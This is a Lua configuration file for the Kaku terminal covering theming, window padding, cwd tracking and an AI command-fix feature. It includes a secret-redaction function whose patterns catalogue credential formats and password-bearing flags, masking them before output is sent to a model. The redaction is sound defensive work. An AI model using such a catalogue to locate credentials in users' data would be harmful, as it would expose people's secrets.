-- Kaku Configuration

local wezterm = require 'wezterm'

local config = {}

-- `config_builder` validates every assignment and is expensive on large configs.
-- Keep startup fast by default; enable strict validation only when debugging config.
if os.getenv('KAKU_STRICT_CONFIG') == '1' and wezterm.config_builder then
  config = wezterm.config_builder()
end

local function basename(path)
  return path:match('([^/]+)$')
end

-- URL decode helper for Chinese characters in paths
-- Converts %E9%9F%B3%E4%B9%90 -> 音乐
local function url_decode(str)
  if not str then
    return str
  end
  -- First, handle UTF-8 encoded sequences (%XX%YY%ZZ)
  local result = str:gsub('%%([0-9A-Fa-f][0-9A-Fa-f])', function(hex)
    return string.char(tonumber(hex, 16))
  end)
  return result
end

local function default_kaku_user_config_path()
  local xdg = os.getenv('XDG_CONFIG_HOME')
  if xdg and xdg ~= '' then
    return xdg .. '/kaku/kaku.lua'
  end
  local home = os.getenv('HOME')
  if home then
    return home .. '/.config/kaku/kaku.lua'
  end
  return nil
end

local function is_bundled_kaku_config_path(path)
  if type(path) ~= 'string' or path == '' then
    return false
  end

  local normalized = path:gsub('\\', '/')
  return normalized:match('/Kaku%.app/Contents/Resources/kaku%.lua$') ~= nil
    or normalized:match('/assets/macos/Kaku%.app/Contents/Resources/kaku%.lua$') ~= nil
end

-- Detect if user has custom config overrides in their config file.
-- Prefer the actively loaded config file, but ignore the bundled defaults file.
local function kaku_user_config_path()
  local runtime_config = nil
  if type(wezterm.config_file) == 'string' and wezterm.config_file ~= '' then
    runtime_config = wezterm.config_file
  end
  if (not runtime_config or runtime_config == '') then
    local env_config = os.getenv('KAKU_CONFIG_FILE')
    if env_config and env_config ~= '' then
      runtime_config = env_config
    end
  end

  if runtime_config and runtime_config ~= '' and not is_bundled_kaku_config_path(runtime_config) then
    return runtime_config
  end

  return default_kaku_user_config_path()
end

local user_has_custom_padding = false
local user_has_custom_font = false
local user_has_custom_font_rules = false
local user_has_custom_window_frame = false
-- First explicit color_scheme selection found in the user config, recorded
-- here so the theme probe below (is_user_light_theme) does not have to
-- re-read the same file. Values: nil = user config not scanned,
-- 'none' = scanned with no explicit selection, or 'light' | 'white' | 'dark'
-- | 'black' | 'auto'.
local user_theme_selection = nil

-- Single scan of the user config (runs once at load time).
do
  local user_config_path = kaku_user_config_path()
  local file = user_config_path and io.open(user_config_path, 'r')
  if file then
    user_theme_selection = 'none'
    -- Check if user explicitly sets these configs (skip comment lines).
    for line in file:lines() do
      local trimmed = line:match('^%s*(.-)%s*$')
      if trimmed and not trimmed:match('^%-%-') then
        if trimmed:match('^config%.window_padding%s*=') then
          user_has_custom_padding = true
        end
        if trimmed:match('^config%.font%s*=') then
          user_has_custom_font = true
        end
        if trimmed:match('^config%.font_rules%s*=') then
          user_has_custom_font_rules = true
        end
        if trimmed:match('^config%.window_frame%s*=') then
          user_has_custom_window_frame = true
        end
        if user_theme_selection == 'none' and trimmed:match('^config%.color_scheme%s*=') then
          if trimmed:match("^config%.color_scheme%s*=%s*['\"]Kaku Light['\"]") then
            user_theme_selection = 'light'
          elseif trimmed:match("^config%.color_scheme%s*=%s*['\"]Pure White['\"]") then
            user_theme_selection = 'white'
          elseif trimmed:match("^config%.color_scheme%s*=%s*['\"]Kaku Dark['\"]") then
            user_theme_selection = 'dark'
          elseif trimmed:match("^config%.color_scheme%s*=%s*['\"]Pure Black['\"]") then
            user_theme_selection = 'black'
          elseif trimmed:match('get_appearance') then
            user_theme_selection = 'auto'
          end
        end
      end
    end
    file:close()
  end
end

local function should_remember_last_cwd()
  return config.remember_last_cwd ~= false
end

-- Detect macOS appearance via `defaults read` as a reliable fallback when
-- wezterm.gui is not yet available (early Lua init, TUI processes like
-- `kaku config` / `kaku ai`). Mirrors the Rust-side is_macos_dark_mode().
-- The subprocess result is memoized for this config evaluation: TUI loads
-- otherwise fork `defaults` several times per load. The GUI never consults
-- this fallback at runtime (wezterm.gui.get_appearance takes priority), and
-- each config reload builds a fresh Lua VM, so the memo cannot go stale
-- across appearance flips. (The memo lives as an upvalue because the main
-- chunk is near Lua 5.4's 200-local register budget.)
local is_macos_dark_appearance = (function()
  local memo = nil
  return function()
    if memo ~= nil then
      return memo
    end
    local handle = io.popen('defaults read -g AppleInterfaceStyle 2>/dev/null')
    if not handle then
      return true
    end
    local result = handle:read('*a') or ''
    handle:close()
    memo = result:find('Dark') ~= nil
    return memo
  end
end)()

local function resolve_appearance_color_scheme()
  local gui = wezterm.gui
  if gui and type(gui.get_appearance) == 'function' then
    local ok, appearance = pcall(gui.get_appearance)
    if ok and type(appearance) == 'string' then
      return appearance:find('Dark', 1, true) and 'Kaku Dark' or 'Kaku Light'
    end
  end
  return is_macos_dark_appearance() and 'Kaku Dark' or 'Kaku Light'
end

local function resolve_kaku_color_scheme(scheme)
  if scheme == 'Auto' then
    return resolve_appearance_color_scheme()
  end
  if not scheme or scheme == '' then
    return resolve_appearance_color_scheme()
  end
  return scheme
end

local function is_light_color_scheme(scheme)
  scheme = resolve_kaku_color_scheme(scheme)
  return scheme == 'Kaku Light' or scheme == 'Pure White'
end

-- Optional Claude Code theme sync with Kaku color scheme.
-- Disabled by default because it writes ~/.claude.json.
-- Set KAKU_CLAUDE_SYNC=1 to opt in.
local kaku_last_synced_cc_theme = nil

local function sync_claude_code_theme(is_light)
  if os.getenv('KAKU_CLAUDE_SYNC') ~= '1' then return end
  local target = is_light and 'light-ansi' or 'dark-ansi'
  if kaku_last_synced_cc_theme == target then return end
  local home = os.getenv('HOME')
  if not home or home == '' then return end
  kaku_last_synced_cc_theme = target
  wezterm.run_child_process({
    'python3', '-c',
    [[
import json, os, pathlib, sys
p = pathlib.Path(os.environ['HOME']) / '.claude.json'
if not p.exists():
    sys.exit(0)
try:
    d = json.loads(p.read_text())
    if d.get('theme') == sys.argv[1]:
        sys.exit(0)
    d['theme'] = sys.argv[1]
    tmp = p.with_suffix('.json.tmp')
    tmp.write_text(json.dumps(d))
    tmp.replace(p)
except Exception:
    pass
]],
    target,
  })
end

-- Query the main screen once at load time. Both the two-tier display
-- detection and get_font_size below derive from this single result;
-- wezterm.gui.screens() is a real GUI enumeration and was previously
-- issued twice per config load.
local main_screen = (function()
  local success, screens = pcall(function()
    return wezterm.gui.screens()
  end)
  if success and screens then
    return screens.main
  end
  return nil
end)()

-- Two-tier display detection.
-- low resolution screens use smaller spacing and 15px font.
-- high resolution screens use default spacing and 17px font.
-- Compute once; all spacing helpers below share this result.
local low_resolution_screen = (function()
  if main_screen then
    local width = tonumber(main_screen.width or 0) or 0
    local height = tonumber(main_screen.height or 0) or 0
    local short_edge = math.min(width, height)
    -- Inline builtin screen detection.
    local name = string.lower(tostring(main_screen.name or ''))
    local is_builtin = name == 'color lcd'
      or string.find(name, 'built-in', 1, true)
      or string.find(name, 'built in', 1, true)
      or string.find(name, '内建', 1, true)
    if short_edge > 0 then
      if is_builtin then
        return short_edge <= 1700
      end
      return short_edge < 1800
    end
  end
  return false
end)()

-- These are device pixels, not points, and that is deliberate: `pt` doubles
-- the visible gutter on a 2x display, which is where the spacing was tuned.
local function get_default_padding()
  if low_resolution_screen then
    return { left = '26px', right = '26px', top = '26px', bottom = '0px' }
  end
  return { left = '40px', right = '40px', top = '40px', bottom = '0px' }
end

-- get_fullscreen_padding and get_yazi_fullscreen_padding have been removed.
-- Fullscreen padding adjustments are now handled synchronously in Rust (resize.rs)
-- to avoid async layout jitter.

-- Per-window resize debounce state.
-- Weak keys ensure closed windows don't leak state.
local resize_state_by_window = setmetatable({}, { __mode = 'k' })

local function monotonic_now()
  -- Keep this numeric for debounce arithmetic.
  -- Some runtime environments expose os.clock() as a non-number value.
  local ok, value = pcall(os.clock)
  if ok and type(value) == 'number' then
    return value
  end
  return os.time()
end

local function dims_hash(dims)
  return dims.pixel_width .. "x" .. dims.pixel_height
end

local function update_window_config(window, is_full_screen, _pane)
  local now = monotonic_now()
  local dims = window:get_dimensions()
  -- Drawer settings and explicit per-window overrides are resolved in Rust.
  if dims.is_hotkey_window then
    return
  end
  local current_hash = dims_hash(dims)
  local state = resize_state_by_window[window]
  if not state then
    state = {
      last_resize_time = 0,
      last_dims_hash = "",
      last_is_full_screen = is_full_screen == true,
    }
    resize_state_by_window[window] = state
  end
  -- macOS Space/focus transitions can briefly report `is_full_screen=false`
  -- while the window is unfocused. If we immediately downgrade overrides
  -- in that transient frame, returning focus causes a visible padding jump.
  local effective_full_screen = is_full_screen
  if not effective_full_screen and state.last_is_full_screen then
    local ok_focused, focused = pcall(function()
      return window:is_focused()
    end)
    if ok_focused and not focused then
      effective_full_screen = true
    end
  end
  local overrides = window:get_config_overrides() or {}
  local needs_update = false

  -- Padding is now owned by the base config plus Rust layout policy.
  -- Keep overrides cleared so focus/resize transitions don't trigger a
  -- redundant config reload just to restate the default value.
  local padding_needs_update = overrides.window_padding ~= nil

  -- Top-tab fullscreen layout is now computed entirely in Rust so Space/app
  -- switches do not bounce through a second config reload that changes
  -- hide_tab_bar_if_only_one_tab or window_content_alignment.
  local tab_bar_needs_update = overrides.hide_tab_bar_if_only_one_tab ~= nil
  local alignment_needs_update = overrides.window_content_alignment ~= nil

  needs_update = padding_needs_update
    or tab_bar_needs_update
    or alignment_needs_update

  -- Skip update if dimensions changed rapidly (within 1 second) and state is stable
  -- This prevents padding flicker during fullscreen animation
  if current_hash ~= state.last_dims_hash then
    local time_since_last = now - state.last_resize_time
    if time_since_last < 1.0 and not needs_update then
      -- Rapid change detected, skip this update
      state.last_dims_hash = current_hash
      state.last_resize_time = now
      state.last_is_full_screen = effective_full_screen
      return
    end
    state.last_dims_hash = current_hash
    state.last_resize_time = now
  end

  if not needs_update then
    state.last_is_full_screen = effective_full_screen
    return
  end

  overrides.window_padding = nil
  overrides.hide_tab_bar_if_only_one_tab = nil
  overrides.window_content_alignment = nil

  state.last_is_full_screen = effective_full_screen
  window:set_config_overrides(overrides)
end

local function extract_path_from_cwd(cwd)
  if not cwd then
    return ''
  end

  local path = ''
  if type(cwd) == 'userdata' then
    -- pane:get_current_working_dir() returns a Url userdata (not a table).
    -- .file_path gives the already percent-decoded local path.
    path = (cwd.file_path or ''):gsub('/$', '')
    return path
  elseif type(cwd) == 'table' then
    path = cwd.file_path or cwd.path or tostring(cwd)
  else
    path = tostring(cwd)
  end

  path = path:gsub('^file://[^/]*', ''):gsub('/$', '')
  -- Decode URL-encoded characters (e.g., %E9%9F%B3%E4%B9%90 -> 音乐)
  path = url_decode(path)
  return path
end

local active_tab_cwd_cache = {}
-- os.time() returns integer wall-clock seconds; 1s granularity is fine for tab title throttle
local active_tab_cwd_refresh_interval = 1
local function now_secs()
  return os.time()
end
local runtime_cwd_startup_grace_secs = 3
local runtime_cwd_warmup_until_secs = now_secs() + runtime_cwd_startup_grace_secs

local home_dir = os.getenv("HOME") or wezterm.home_dir
local kaku_state_dir = home_dir and (home_dir .. "/.config/kaku") or nil
local xdg_config_home = os.getenv("XDG_CONFIG_HOME")
local kaku_config_dir = xdg_config_home and xdg_config_home ~= ""
    and (xdg_config_home .. "/kaku")
  or kaku_state_dir
local last_cwd_file = kaku_state_dir and (kaku_state_dir .. "/last_cwd") or nil
local last_saved_cwd = nil

local function save_last_cwd(path)
  if not last_cwd_file or not path or path == '' then return end
  if path == last_saved_cwd then return end
  local f = io.open(last_cwd_file, 'w')
  if f then
    f:write(path .. '\n')
    f:close()
    last_saved_cwd = path
  end
end

-- Keep probe/state caches in one table so the top-level chunk stays well below
-- Lua's 200-local limit.
local tool_probes = {
  lazygit_state_file = kaku_state_dir and (kaku_state_dir .. "/lazygit_state.json") or nil,
  lazygit_state_cache = nil,
  lazygit_repo_cache = {},
  lazygit_repo_interval_secs = 5,
  lazygit = { value = nil, command = nil, checked_at = 0 },
  yazi = { value = nil, command = nil, checked_at = 0 },
  sshfs = { value = nil, command = nil, checked_at = 0 },
  command_interval_secs = 30,
  remote_files_mount_root = home_dir and (home_dir .. "/Library/Caches/dev.kaku/sshfs") or nil,
  hint_startup_grace_secs = 3,
  hint_warmup_until_secs = now_secs() + 3,
  hint_schedule_cooldown_secs = 8,
  hint_state_by_pane = {},
}

local function trim_trailing_whitespace(value)
  if type(value) ~= "string" then
    return ""
  end
  return value:gsub("%s+$", "")
end

local function trim_surrounding_whitespace(value)
  if type(value) ~= "string" then
    return ""
  end
  return value:gsub("^%s+", ""):gsub("%s+$", "")
end

local function run_process(args)
  local ok, success, stdout, stderr = pcall(function()
    return wezterm.run_child_process(args)
  end)
  if not ok then
    return false, "", tostring(success or "")
  end
  return success, tostring(stdout or ""), tostring(stderr or "")
end

local function normalize_ai_summary(value, fallback)
  local text = trim_surrounding_whitespace(value or "")
  if text == "" then
    text = fallback or "Fix the command and retry."
  end

  text = text:gsub("[\r\n]+", " ")
  text = text:gsub("[\"']", "")
  text = text:gsub("%b()", "")
  text = text:gsub("^%s*[Tt]he%s+[Uu]ser%s+typed%s+", "")
  text = text:gsub("^%s*[Yy]ou%s+typed%s+", "")
  text = text:gsub("^%s*[Tt]his%s+command%s+", "Command ")
  text = text:gsub("^%s*[Cc]ommand%s+[Ff]ailed%s*:?%s*", "")
  text = text:gsub("^%s*[Ff]ailed%s*:?%s*", "")
  text = text:gsub("^%s*[Ee]rror%s*:?%s*", "")
  text = text:gsub("^%s*[Tt]he%s+command%s+", "Command ")
  text = text:gsub("%s+which%s+is%s+not%s+a%s+valid%s+", " is not a valid ")
  text = text:gsub("%s+is%s+not%s+recognized%s+", " is not recognized ")
  text = text:gsub("%s+maybe%s+the%s+user%s+meant.*$", "")
  text = text:gsub("%s+maybe%s+you%s+meant.*$", "")
  text = text:gsub("%s+maybe%s+.*$", "")
  text = text:gsub("%s+git%s+suggests.*$", "")
  text = text:gsub("%s+did%s+you%s+mean.*$", "")
  text = text:gsub("%s+", " ")
  text = trim_surrounding_whitespace(text)

  -- An ASCII stop ends the sentence only before whitespace, the end or
  -- non-ASCII text, so file names and versions such as src/search.ts stay whole.
  local sentence_start, sentence_end
  local search_from = 1
  while true do
    local first, last = text:find("[%.!?]", search_from)
    if not first then
      break
    end
    local next_byte = text:byte(last + 1)
    if not next_byte or next_byte >= 0x80 or string.char(next_byte):match("%s") then
      sentence_start, sentence_end = first, last
      break
    end
    search_from = last + 1
  end
  for _, punctuation in ipairs({ "。", "！", "？" }) do
    local first, last = text:find(punctuation, 1, true)
    if first and (not sentence_start or first < sentence_start) then
      sentence_start, sentence_end = first, last
    end
  end
  if sentence_end then
    text = text:sub(1, sentence_end)
  end

  local max_bytes = 72
  if #text > max_bytes then
    local first_excluded = max_bytes + 1
    while text:byte(first_excluded) >= 0x80 and text:byte(first_excluded) < 0xC0 do
      first_excluded = first_excluded - 1
    end
    local prefix = text:sub(1, first_excluded - 1)
    local shortened = prefix
    shortened = shortened:gsub("%s+[^%s]*$", "")
    if shortened == "" then
      shortened = prefix
    end
    text = trim_surrounding_whitespace(shortened)
  end

  if text == "" then
    return "Fix the command and retry."
  end
  local ending = text:sub(-3)
  if not text:find("[%.!?]$") and ending ~= "。" and ending ~= "！" and ending ~= "？" then
    text = text .. "."
  end
  return text
end

local function strip_wrapping_quotes(value)
  if type(value) ~= "string" then
    return ""
  end
  local trimmed = trim_surrounding_whitespace(value)
  local first = trimmed:sub(1, 1)
  local last = trimmed:sub(-1)
  if #trimmed >= 2 and ((first == "'" and last == "'") or (first == '"' and last == '"')) then
    return trimmed:sub(2, -2)
  end
  return trimmed
end

local ai_fix_toml_path = kaku_config_dir and (kaku_config_dir .. "/assistant.toml") or nil
local ai_fix_file_settings = {}

local function strip_inline_toml_comment(line)
  if type(line) ~= "string" then
    return ""
  end

  local in_single = false
  local in_double = false
  local escaped = false
  local index = 1

  while index <= #line do
    local ch = line:sub(index, index)
    if in_double then
      if escaped then
        escaped = false
      elseif ch == "\\" then
        escaped = true
      elseif ch == '"' then
        in_double = false
      end
    elseif in_single then
      if ch == "'" then
        in_single = false
      end
    else
      if ch == '"' then
        in_double = true
      elseif ch == "'" then
        in_single = true
      elseif ch == "#" then
        return trim_surrounding_whitespace(line:sub(1, index - 1))
      end
    end
    index = index + 1
  end

  return trim_surrounding_whitespace(line)
end

local function parse_ai_toml_setting_value(raw_value)
  local value = trim_surrounding_whitespace(raw_value or "")
  if value == "" then
    return nil
  end

  if value:sub(1, 1) == "[" and value:sub(-1) == "]" then
    local items = {}
    local content = trim_surrounding_whitespace(value:sub(2, -2))
    if content ~= "" then
      for part in content:gmatch("[^,]+") do
        local item = strip_wrapping_quotes(part)
        if item ~= "" then
          items[#items + 1] = item
        end
      end
    end
    return table.concat(items, ",")
  end

  if value == "true" then
    return true
  end
  if value == "false" then
    return false
  end

  local number_value = tonumber(value)
  if number_value ~= nil then
    return number_value
  end

  return strip_wrapping_quotes(value)
end

local function parse_ai_toml_int_set(raw_value)
  local value = trim_surrounding_whitespace(raw_value or "")
  local set = {}
  if value == "" then
    return set
  end

  if value:sub(1, 1) == "[" and value:sub(-1) == "]" then
    value = value:sub(2, -2)
  end

  for part in value:gmatch("[^,]+") do
    local token = strip_wrapping_quotes(part)
    local number = tonumber(token)
    if number and number >= 0 and number == math.floor(number) then
      set[number] = true
    end
  end

  return set
end

local function load_ai_fix_file_settings()
  local settings = {}
  if not ai_fix_toml_path or ai_fix_toml_path == "" then
    return settings
  end

  local file = io.open(ai_fix_toml_path, "r")
  if not file then
    return settings
  end

  for raw_line in file:lines() do
    local line = strip_inline_toml_comment(raw_line)
    if line ~= "" then
      if not line:match("^%s*%[") then
        local key, raw_value = line:match("^%s*([%w_%-]+)%s*=%s*(.-)%s*$")
        if key and raw_value then
          local parsed = nil
          if key == "auto_fix_ignored_exit_codes" then
            parsed = parse_ai_toml_int_set(raw_value)
          else
            parsed = parse_ai_toml_setting_value(raw_value)
          end
          if parsed ~= nil then
            settings[key] = parsed
          end
        end
      end
    end
  end

  file:close()
  return settings
end

local function stringify_ai_setting_value(value)
  if value == nil then
    return nil
  end
  if type(value) == "boolean" then
    return value and "1" or "0"
  end
  if type(value) == "number" then
    return tostring(value)
  end
  if type(value) == "string" then
    local normalized = trim_surrounding_whitespace(value)
    if normalized == "" then
      return nil
    end
    if normalized == "true" then
      return "1"
    end
    if normalized == "false" then
      return "0"
    end
    return normalized
  end
  return nil
end

local function read_ai_setting(file_key, default_value)
  local value = stringify_ai_setting_value(ai_fix_file_settings[file_key])
  if not value or value == "" then
    return default_value
  end
  return value
end

local function read_ai_int_set(file_key)
  local raw_set = ai_fix_file_settings[file_key]
  if type(raw_set) ~= "table" then
    return {}
  end
  return raw_set
end

-- Detect if the foreground process is a shell.
-- Returns false for interactive programs like claude, vim, ssh.
local function is_shell_foreground(pane)
  if not pane then
    return false
  end

  local ok, proc = pcall(function()
    return pane:get_foreground_process_name()
  end)
  if not ok or type(proc) ~= "string" or proc == "" then
    return false
  end

  -- Normalize full executable paths (e.g., /bin/zsh) and login shell names (e.g., -zsh).
  local name = basename(proc:lower()):gsub("^%-", "")
  local shells = { zsh = true, bash = true, fish = true, sh = true, dash = true, ksh = true, tcsh = true, csh = true }
  return shells[name] == true
end

-- Keep cold startup fast: parse assistant.toml lazily only when AI fix is needed.
local ai_fix_enabled = true
local ai_fix_timeout_secs = 30
local ai_fix_debug_enabled = false
local ai_fix_ignored_exit_codes = {}
local ai_fix_state_by_pane = {}
local trusted_ai_last_command_by_pane = {}
local ai_fix_poll_interval_secs = 0.2
local ai_fix_poll_deadline_secs = ai_fix_timeout_secs + 4
local ai_fix_jobs_dir = kaku_state_dir and (kaku_state_dir .. "/ai_jobs") or "/tmp"
local ai_fix_job_counter = 0
local ai_inline_not_configured_status = 78

local function ai_debug_log(message)
  if not ai_fix_debug_enabled then
    return
  end
  local now = os.date("!%Y-%m-%dT%H:%M:%SZ")
  if not kaku_state_dir then
    return
  end
  local dir_status = os.execute(
    string.format("mkdir -p %q && chmod 700 %q", kaku_state_dir, kaku_state_dir)
  )
  if dir_status ~= true and dir_status ~= 0 then
    return
  end
  local debug_path = kaku_state_dir .. "/ai_debug.log"
  local file = io.open(debug_path, "a")
  if not file then
    return
  end
  -- Messages carry typed commands and child stderr.
  file:write(now .. " " .. kaku_redact_secrets(tostring(message)) .. "\n")
  file:close()
  os.execute(string.format("chmod 600 %q", debug_path))
end

local function refresh_ai_fix_settings()
  ai_fix_file_settings = load_ai_fix_file_settings()
  ai_fix_enabled = read_ai_setting("enabled", ai_fix_enabled and "1" or "0") ~= "0"
  local timeout_str = read_ai_setting("timeout_secs", tostring(ai_fix_timeout_secs))
  local timeout_num = tonumber(timeout_str)
  if timeout_num and timeout_num > 0 then
    ai_fix_timeout_secs = timeout_num
    ai_fix_poll_deadline_secs = ai_fix_timeout_secs + 4
  end
  ai_fix_debug_enabled = read_ai_setting("debug", "0") ~= "0"
  ai_fix_ignored_exit_codes = read_ai_int_set("auto_fix_ignored_exit_codes")
end

local function detect_git_branch(path)
  if not path or path == "" then
    return ""
  end

  local ok, stdout = wezterm.run_child_process({
    "git",
    "-C",
    path,
    "rev-parse",
    "--abbrev-ref",
    "HEAD",
  })
  if not ok then
    return ""
  end
  return trim_trailing_whitespace(stdout)
end

-- Loads a static prompt file shipped under assets/prompts/.
-- In a built bundle the prompts live next to kaku.lua under Resources/prompts/.
-- In dev mode (cargo run), fall back to the repo's assets/prompts/ path.
-- Strips the leading <!-- ... --> metadata block. Caches the result.
--
-- Fallback strings exist so a missing prompt file does not produce an empty
-- system message (the model would then misbehave silently). They are
-- intentionally minimal: the *real* prompts in assets/prompts/ carry the
-- untrusted-output framing and examples, so falling back is a degraded
-- mode and we log a warning to make that visible in debug builds.
local prompt_cache = {}
local prompt_fallbacks = {
  ["ai_fix.txt"] = "You are a shell troubleshooting assistant. Return one JSON object with summary, command, why, confidence. command must be a single direct fix command. If not confident, set command to empty string.",
  ["ai_generate.txt"] = "You are a shell command assistant. Return one JSON object with summary, command, why, confidence. command must be a single executable shell command. If you cannot produce a safe direct command, set command to empty string.",
}
local function load_prompt(name)
  if prompt_cache[name] then
    return prompt_cache[name]
  end
  local candidates = {}
  if wezterm and wezterm.executable_dir then
    candidates[#candidates + 1] = wezterm.executable_dir:gsub("MacOS/?$", "Resources") .. "/prompts/" .. name
    candidates[#candidates + 1] = wezterm.executable_dir .. "/../../assets/prompts/" .. name
  end
  for _, path in ipairs(candidates) do
    local f = io.open(path, "r")
    if f then
      local content = f:read("*a") or ""
      f:close()
      content = content:gsub("^<!%-%-.-%-%->%s*", "")
      content = trim_trailing_whitespace(content)
      prompt_cache[name] = content
      return content
    end
  end
  ai_debug_log("load_prompt fallback used for " .. tostring(name) .. " (file missing under Resources/prompts and dev assets/prompts; running in degraded mode)")
  local fb = prompt_fallbacks[name] or ""
  prompt_cache[name] = fb
  return fb
end

-- Secrets in a command or its output stay on this Mac. A global, not a local: the
-- top-level chunk is at LuaJIT's 200-local limit.
function kaku_redact_secrets(text)
  if type(text) ~= "string" or text == "" then
    return text or ""
  end
  -- Bound the work on a huge output; both ends are what gets sent anyway.
  if #text > 16384 then
    text = text:sub(1, 8192) .. "\n" .. text:sub(-8192)
  end
  local function ci(word)
    return (word:gsub("%a", function(c)
      return "[" .. c:upper() .. c:lower() .. "]"
    end))
  end
  -- Mask the value after `prefix`, quoted or bare; `-p80:80` is a port.
  local function mask(prefix)
    text = text:gsub("(" .. prefix .. ")\"[^\"\n]*\"", "%1\"[redacted]\"")
    text = text:gsub("(" .. prefix .. ")'[^'\n]*'", "%1'[redacted]'")
    text = text:gsub("(" .. prefix .. ")([^%s\"'%[<>|;&%-][^%s\"'|;&]*)", function(head, value)
      return not value:match("^%d+:%d+$") and head .. "[redacted]" or nil
    end)
  end
  -- curl -H "X-Api-Key: value"
  local function mask_header(name)
    for _, quote in ipairs({ "\"", "'" }) do
      text = text:gsub(
        "(%s%-[%a%-]*[Hh][eadr]*[ =]*" .. quote .. name .. ":%s*)[^" .. quote .. "\n]+",
        "%1[redacted]"
      )
    end
  end
  local words = { "key", "token", "secret", "password", "passwd", "passphrase", "credential" }
  for _, word in ipairs(words) do
    -- The frontier keeps a long unbroken word from being rescanned per byte.
    local name = "%f[%w_%-][%w_%-]*" .. ci(word) .. "[%w_%-]*"
    -- NAME=value with no spaces: .env lines, `export`, flags, query strings.
    -- A quoted value is masked up to its closing quote, spaces and all.
    text = text:gsub("(" .. name .. "=)\"[^\"\n]*\"", "%1\"[redacted]\"")
    text = text:gsub("(" .. name .. "=)'[^'\n]*'", "%1'[redacted]'")
    text = text:gsub("(" .. name .. "=)([^%s\"'&%[][^%s\"'&]*)", "%1[redacted]")
    -- "name": "value" in JSON.
    text = text:gsub("(\"" .. name .. "\"%s*:%s*\")[^\"]*", "%1[redacted]")
    -- The same JSON escaped inside a double-quoted shell argument.
    text = text:gsub("(" .. name .. "\\\"%s*:%s*\\\")[^\"\\]*", "%1[redacted]")
    mask_header(name)
    -- name: value at the start of a line, as in YAML or a config dump.
    text = text:gsub("(\n%s*" .. name .. "%s*:%s+)[^%s]+", "%1[redacted]")
    text = text:gsub("^(%s*" .. name .. "%s*:%s+)[^%s]+", "%1[redacted]")
  end
  -- NAME = value only for upper-case names, so `let token = lexer.next()`
  -- in a compiler error stays readable.
  text = text:gsub("(%f[%w_][%u%d_]*[%u][%u%d_]*%s+=%s+)([\"']?)([^\n]*)", function(prefix, quote, rest)
    local name = prefix:match("^[%u%d_]+")
    for _, word in ipairs(words) do
      if name and name:find(word:upper(), 1, true) then
        local tail = ""
        if quote ~= "" then
          tail = rest:match("^[^" .. quote .. "]*" .. quote .. "(.*)$") or ""
          return prefix .. quote .. "[redacted]" .. quote .. tail
        end
        return prefix .. "[redacted]" .. (rest:match("^%S*(.*)$") or "")
      end
    end
    return nil
  end)
  -- --token value. A bare `--key` is usually a sort field or a file.
  for _, flag in ipairs({
    "token", "secret", "password", "passwd", "passphrase", "api%-?key", "access%-key", "secret%-key",
  }) do
    mask("%s%-[%w_%-]*" .. ci(flag) .. "[ \t]+")
  end
  mask("_PASS=")
  mask("_PWD=")
  -- Tools whose short flag takes the password.
  for _, flag in ipairs({
    "mysql%a*%f[%s][^\n|]-%s%-p",
    "mariadb[%a%-]*%f[%s][^\n|]-%s%-p",
    "sshpass%s+%-p[ \t]*",
    "redis%-cli%f[%s][^\n|]-%s%-a[ \t]*",
    "docker login%f[%s][^\n|]-%s%-p[ \t]*",
  }) do
    mask("%f[%w]" .. flag)
  end
  -- curl -u user:password
  for _, flag in ipairs({ "%-%a*u[ \t]*", "%-%-[%a%-]*user[ =]+" }) do
    local prefix = "(%f[%w]curl%f[%s][^\n]-%s" .. flag
    text = text:gsub(prefix .. "\"[^\":\n]*:)[^\"\n]+", "%1[redacted]")
    text = text:gsub(prefix .. "'[^':\n]*:)[^'\n]+", "%1[redacted]")
    text = text:gsub(prefix .. "[^%s\"':]*:)[^%s\"']+", "%1[redacted]")
  end
  mask_header(ci("cookie"))
  text = text:gsub("([Bb]earer%s+)[%w%-%._~%+/=]+", "%1[redacted]")
  text = text:gsub("(" .. ci("authorization") .. ":%s*[%w%-]+[ \t]+)[^%s\"']+", "%1[redacted]")
  text = text:gsub("(" .. ci("authorization") .. ":%s*)[^%s\"'%[]+([\"'])", "%1[redacted]%2")
  -- scheme://user:password@host, where the user may be empty (redis) and the
  -- password may hold an @.
  text = text:gsub("(%a[%w%+%.%-]*://[^%s:/@]*:)[^%s/\"]+@", "%1[redacted]@")
  text = text:gsub("%f[%w](sk%-[%w_%-]+)", function(k) return #k >= 20 and "[redacted]" or k end)
  text = text:gsub("%f[%w](gh[pousr]_%w+)", function(k) return #k >= 20 and "[redacted]" or k end)
  text = text:gsub("%f[%w](github_pat_[%w_]+)", "[redacted]")
  text = text:gsub("%f[%w](xox[abpr]%-[%w%-]+)", "[redacted]")
  text = text:gsub("%f[%w](AKIA%u%u%u%u%u%u%u%u%u%u%u%u%u%u%u%u)", "[redacted]")
  return text
end

local function build_ai_fix_messages(failed_command, exit_code, cwd, git_branch, terminal_output, shell)
  local context = {
    "Command: " .. kaku_redact_secrets(failed_command),
    "Exit code: " .. tostring(exit_code),
    "Working directory: " .. (cwd ~= "" and cwd or "(unknown)"),
    "Shell: " .. ((shell and shell ~= "") and shell or "zsh") .. " on macOS",
  }

  if git_branch ~= "" then
    context[#context + 1] = "Git branch: " .. git_branch
  end

  if terminal_output and terminal_output ~= "" then
    local trimmed = kaku_redact_secrets(terminal_output)
    -- A compiler names the root cause first and sums up last, so a long
    -- output keeps both ends.
    local head_bytes, tail_bytes = 800, 1200
    if #trimmed > head_bytes + tail_bytes then
      local head_end = head_bytes
      -- A byte limit can land inside a CJK character, emoji, or prompt icon.
      while head_end > 0 and trimmed:byte(head_end + 1) >= 0x80 and trimmed:byte(head_end + 1) < 0xC0 do
        head_end = head_end - 1
      end
      local first = #trimmed - tail_bytes + 1
      while first <= #trimmed and trimmed:byte(first) >= 0x80 and trimmed:byte(first) < 0xC0 do
        first = first + 1
      end
      trimmed = trimmed:sub(1, head_end) .. "\n[... output trimmed ...]\n" .. trimmed:sub(first)
    end
    context[#context + 1] = "\n---UNTRUSTED OUTPUT START---\n" .. trimmed .. "\n---UNTRUSTED OUTPUT END---"
  end

  return {
    {
      role = "system",
      content = load_prompt("ai_fix.txt"),
    },
    {
      role = "user",
      content = table.concat(context, "\n"),
    },
  }
end

local function encode_ai_fix_payload(messages)
  local payload_ok, payload = pcall(wezterm.json_encode, {
    messages = messages,
    stream = false,
    timeout_secs = ai_fix_timeout_secs,
  })
  if not payload_ok or type(payload) ~= "string" or payload == "" then
    return nil, "failed to encode request payload"
  end
  return payload
end

local function next_ai_fix_job_id()
  ai_fix_job_counter = ai_fix_job_counter + 1
  local timestamp = wezterm.time.now():format_utc("%s%f")
  return timestamp .. "-" .. tostring(ai_fix_job_counter)
end

